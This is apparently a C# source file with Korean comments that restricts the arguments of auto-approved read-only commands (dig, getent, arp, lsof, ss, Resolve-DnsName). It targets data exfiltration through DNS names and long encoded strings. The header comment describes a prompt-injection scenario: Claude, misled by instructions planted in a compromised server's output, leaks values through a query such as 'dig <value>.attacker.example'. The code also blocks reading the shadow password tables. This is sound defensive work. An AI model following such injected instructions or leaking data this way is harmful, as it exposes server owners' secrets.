// 자동 승인된 명령의 인자가 데이터를 밖으로 실어 나르는 길을 좁힌다 — 이름 조회 대상(DNS) · 길고 뜻 없는 문자열
using System;
using System.Collections.Generic;
using System.Linq;
using System.Net;
using System.Net.Sockets;
using System.Text.RegularExpressions;

namespace Nubis;

public static partial class ReadOnlyCommands
{
    // 명령의 인자도 밖으로 나가는 데이터다. 침해된 서버의 출력에 심은 지시에 속은 Claude 가 다른 서버에서 읽은 값을
    //   ① dig <값>.공격자.example 처럼 조회할 이름에 싣거나  ② grep <값> /var/log/syslog 처럼 공격자 서버로 가는 명령 글자에 실으면
    // "서버를 바꾸지 않는 조회" 라도 유출이 된다. ①은 대상을 정해진 것으로 제한해 막고, ②는 길이와 모양으로 한 번에 실을 수 있는 양을 줄인다
    // (사람이 읽는 짧은 낱말까지 가려낼 수는 없다 — 남는 한계는 docs/guide 에 적었다).

    // ================================================================ 이름 조회 · 접속 대상

    [ThreadStatic] private static HashSet<string>? _knownHosts;

    private static readonly Regex HostNameRx = new(@"^[A-Za-z0-9_](?:[A-Za-z0-9_.-]*[A-Za-z0-9_])?\z", ReadOpts);
    private static readonly Regex Ipv4Rx = new(@"^(?:(?:25[0-5]|2[0-4][0-9]|1[0-9][0-9]|[1-9]?[0-9])\.){3}(?:25[0-5]|2[0-4][0-9]|1[0-9][0-9]|[1-9]?[0-9])\z", ReadOpts);
    private static readonly Regex Ipv6CharsRx = new(@"^[0-9A-Fa-f:.]+\z", ReadOpts);

    private static HashSet<string>? KnownHostSet(IEnumerable<string>? hosts) =>
        hosts?.Select(h => h.Trim()).Where(h => h.Length > 0 && (HostNameRx.IsMatch(h) || IsIpLiteral(h))).ToHashSet(StringComparer.OrdinalIgnoreCase);

    /// <summary>IP 리터럴 (점 네 자리 IPv4 · 영역 지정 없는 IPv6). 1 · 0x7f.1 처럼 줄여 쓴 IPv4 는 아니다</summary>
    private static bool IsIpLiteral(string x) =>
        Ipv4Rx.IsMatch(x) || (x.Contains(':') && Ipv6CharsRx.IsMatch(x) && IPAddress.TryParse(x, out var ip) && ip.AddressFamily == AddressFamily.InterNetworkV6);

    /// <summary>이름을 풀거나 패킷을 보내도 되는 대상: IP 리터럴 · localhost · 등록된 호스트의 주소와 정확히 같은 것. 임의 도메인 이름은 승인 창으로</summary>
    private static bool NetTargetOk(string x) =>
        IsIpLiteral(x) || x.Equals("localhost", StringComparison.OrdinalIgnoreCase) || _knownHosts?.Contains(x) == true;

    private static readonly HashSet<string> DnsTypes = new(StringComparer.OrdinalIgnoreCase)
    {
        "a", "aaaa", "any", "ns", "soa", "mx", "txt", "ptr", "srv", "cname", "caa", "ds", "dnskey", "rrsig", "nsec", "nsec3", "naptr", "tlsa", "sshfp",
        "svcb", "https", "spf", "in", "ch", "hs",
    };

    /// <summary>dig 의 + 옵션: 출력 · 재시도 조절만. +domain= · +ednsopt= · +subnet= 처럼 이름 · 데이터를 덧붙이는 것은 뺐다</summary>
    private static readonly Regex DigPlusRx = new(
        @"^\+(?:(?:no)?(?:short|all|answer|authority|additional|question|comments|stats|cmd|trace|tcp|vc|recurse|rec|ttlid|ttlunits|identify|multiline|dnssec|edns|nssearch|qr|crypto|search)" +
        @"|(?:time|timeout|tries|retry|bufsize)=[0-9]{1,4})\z", ReadOpts);

    /// <summary>dig: 조회 대상은 NetTargetOk 만. @서버 · -f(파일) · -k/-y(TSIG 키) 등 모르는 옵션은 거부</summary>
    private static bool ShDigOk(List<string> a)
    {
        for (var i = 0; i < a.Count; i++)
        {
            var x = a[i];
            if (x[0] == '+') { if (!DigPlusRx.IsMatch(x)) return false; continue; }
            if (x[0] != '-') { if (!DnsTypes.Contains(x) && !NetTargetOk(x)) return false; continue; }
            if (x is "-4" or "-6" or "-r" or "-u" or "-v" or "-h") continue;
            if (x.Length < 2 || "xqtcpb".IndexOf(x[1]) < 0) return false;
            var val = x.Length > 2 ? x[2..] : At(a, ++i);
            var ok = x[1] switch
            {
                'x' or 'b' => IsIpLiteral(val),
                'q' => NetTargetOk(val),
                'p' => PositiveAtMost(val, 65535),
                _ => DnsTypes.Contains(val),   // -t · -c
            };
            if (!ok) return false;
        }
        return true;
    }

    /// <summary>getent: 비밀번호 해시 표는 거부, hosts · ahosts* · networks 는 이름을 DNS 로 푼다 → 대상은 NetTargetOk 만</summary>
    private static bool ShGetentOk(List<string> a)
    {
        if (a.Any(x => x.Equals("shadow", StringComparison.OrdinalIgnoreCase) || x.Equals("gshadow", StringComparison.OrdinalIgnoreCase))) return false;
        bool ResolvesNames(string x) => x is "hosts" or "ahosts" or "ahostsv4" or "ahostsv6" or "networks";
        return !a.Any(ResolvesNames) || a.All(x => x.StartsWith('-') || ResolvesNames(x) || NetTargetOk(x));
    }

    /// <summary>arp: 위치 인자(호스트)는 이름을 풀 수 있다. -i · -H · -t 는 다음 낱말이 값</summary>
    private static bool ShArpTargetsOk(List<string> a)
    {
        for (var i = 0; i < a.Count; i++)
        {
            if (a[i].StartsWith('-')) { if (IsShortOpt(a[i]) && a[i][^1] is 'i' or 'H' or 't') i++; continue; }
            if (!NetTargetOk(a[i])) return false;
        }
        return true;
    }

    /// <summary>lsof -i [프로토콜]@호스트[:포트]: 호스트 이름을 푼다</summary>
    private static bool ShLsofTargetsOk(List<string> a) => a.All(x =>
    {
        var at = x.IndexOf('@');
        return at < 0 || SocketHostOk(x[(at + 1)..]);
    });

    private static readonly Regex SsHostWordRx = new(@"(?:^|[\s(!&|])(?:dst|src)\b[\s=!]*([^\s()]*)", ReadOpts);

    /// <summary>ss 의 필터(dst · src 호스트)는 이름을 푼다. 그 자리의 낱말과, 점이 든 이름 모양의 낱말은 NetTargetOk 만</summary>
    private static bool ShSsTargetsOk(List<string> a)
    {
        var filter = string.Join(' ', a.Where(x => !x.StartsWith('-')));
        if (SsHostWordRx.Matches(filter).Any(m => !SocketHostOk(m.Groups[1].Value))) return false;
        return filter.Split(new[] { ' ', '\t', '(', ')', '=', '!' }, StringSplitOptions.RemoveEmptyEntries)
            .Where(w => w.Contains('.') && w.Any(char.IsAsciiLetter)).All(SocketHostOk);
    }

    /// <summary>주소[:포트] · [IPv6]:포트 · 주소/길이 에서 주소 부분이 NetTargetOk (비었거나 * 면 조건 없음)</summary>
    private static bool SocketHostOk(string s)
    {
        var h = s;
        if (h.StartsWith('['))
        {
            var end = h.IndexOf(']');
            if (end < 0) return false;
            h = h[1..end];
        }
        else if (!IsIpLiteral(h))
        {
            var cut = h.IndexOfAny(new[] { ':', '/' });
            if (cut >= 0) h = h[..cut];
        }
        return h.Length == 0 || h == "*" || NetTargetOk(h);
    }

    private static readonly HashSet<string> PsDnsSwitches = new(StringComparer.Ordinal)
    {
        "dnsonly", "cacheonly", "nohostsfile", "dnssecok", "dnsseccd", "norecursion", "quicktimeout", "tcponly", "noidn",
        "llmnrnetbiosonly", "llmnrfallback", "llmnronly", "netbiosfallback",
    };

    /// <summary>Resolve-DnsName: -Name(첫 위치 인자, 쉼표 목록 포함)은 NetTargetOk 만, -Type(둘째)은 레코드 형식만. 모르는 매개변수 · 약어는 거부</summary>
    private static bool PsResolveDnsOk(List<PsTok> args, out string reason)
    {
        reason = "";
        var positional = 0;
        for (var k = 0; k < args.Count; k++)
        {
            var name = "";
            var val = args[k].Text;
            if (args[k].Kind == PsKind.Word && PsParamName(val, out var p))
            {
                var colon = val.IndexOf(':');
                if (PsDnsSwitches.Contains(p) && colon < 0) continue;
                if (p is not ("name" or "type" or "erroraction" or "ea")) { reason = $"Resolve-DnsName 의 허용되지 않는 매개변수 {val}"; return false; }
                name = p;
                if (colon >= 0) val = val[(colon + 1)..];
                else if (k + 1 < args.Count) val = args[++k].Text;
                else { reason = "Resolve-DnsName 매개변수에 값이 없음"; return false; }
            }
            else name = ++positional == 1 ? "name" : "type";
            if (name is "erroraction" or "ea") continue;
            while (true)
            {
                if (name == "name" ? !NetTargetOk(val) : !DnsTypes.Contains(val))
                { reason = $"조회 대상은 IP · localhost · 등록된 호스트 주소만 (임의 이름은 DNS 로 값이 나갈 수 있음): {val}"; return false; }
                if (k + 2 >= args.Count || args[k + 1].Kind != PsKind.Comma) break;
                k += 2;
                val = args[k].Text;
            }
        }
        return true;
    }

    // ================================================================ 길고 뜻 없는 문자열 (인코딩한 값)

    /// <summary>자동 승인하는 명령의 길이 상한. 점검 명령 여럿을 이어도 보통 이 안이다</summary>
    internal const int MaxAutoApproveLength = 300;

    private const int MaxWordLength = 128;

    /// <summary>
    /// 공백으로 나눈 낱말 하나가 너무 길거나 인코딩한 값(base64 · 16진수 · 액세스 키)처럼 보인다. 로그 경로 · 파드 이름 · 이벤트 로그 이름처럼
    /// 구분자로 나뉘고 읽을 수 있는 낱말은 걸리지 않게 조각 단위로 본다. IP 리터럴 · 등록된 호스트 주소는 제외
    /// </summary>
    private static bool HasOpaqueWord(string command, CommandShell shell, out string word)
    {
        foreach (var (text, _) in TokensWithQuote(command, shell == CommandShell.Cmd ? DoubleQuoteOnly : BothQuotes))
            foreach (var w in text.Split(new[] { ' ', '\t' }, StringSplitOptions.RemoveEmptyEntries))
                if (IsOpaqueWord(w)) { word = w; return true; }
        word = "";
        return false;
    }

    private static bool IsOpaqueWord(string w)
    {
        if (w.Length > MaxWordLength) return true;
        if (w.Length < 20 || IsIpLiteral(w) || _knownHosts?.Contains(w) == true) return false;
        int alnum = 0, digits = 0, alnumFlips = 0;       // 영숫자만 이어진 조각
        int b64 = 0, b64Flips = 0;                       // 영숫자 + / = 로 이어진 조각
        int hex = 0;                                     // 16진 숫자와 - : 로 이어진 조각 (UUID · 지문)
        var flips = 0;                                   // 낱말 전체의 글자 ↔ 숫자 바뀜
        for (var i = 0; i < w.Length; i++)
        {
            var c = w[i];
            var isAlnum = char.IsAsciiLetterOrDigit(c);
            var flip = isAlnum && i > 0 && char.IsAsciiLetterOrDigit(w[i - 1]) && char.IsAsciiDigit(c) != char.IsAsciiDigit(w[i - 1]);
            if (flip) { flips++; alnumFlips++; b64Flips++; }
            if (isAlnum) { alnum++; if (char.IsAsciiDigit(c)) digits++; }
            else { alnum = 0; digits = 0; alnumFlips = 0; }
            if (isAlnum || c is '+' or '/' or '=') b64++; else { b64 = 0; b64Flips = 0; }
            if (char.IsAsciiHexDigit(c)) hex++; else if (c is not ('-' or ':')) hex = 0;
            if (alnum >= 40 || (alnum >= 20 && (alnumFlips >= 2 || digits == alnum)) || (b64 >= 32 && b64Flips >= 6) || hex >= 32 || flips >= 16) return true;
        }
        return false;
    }
}
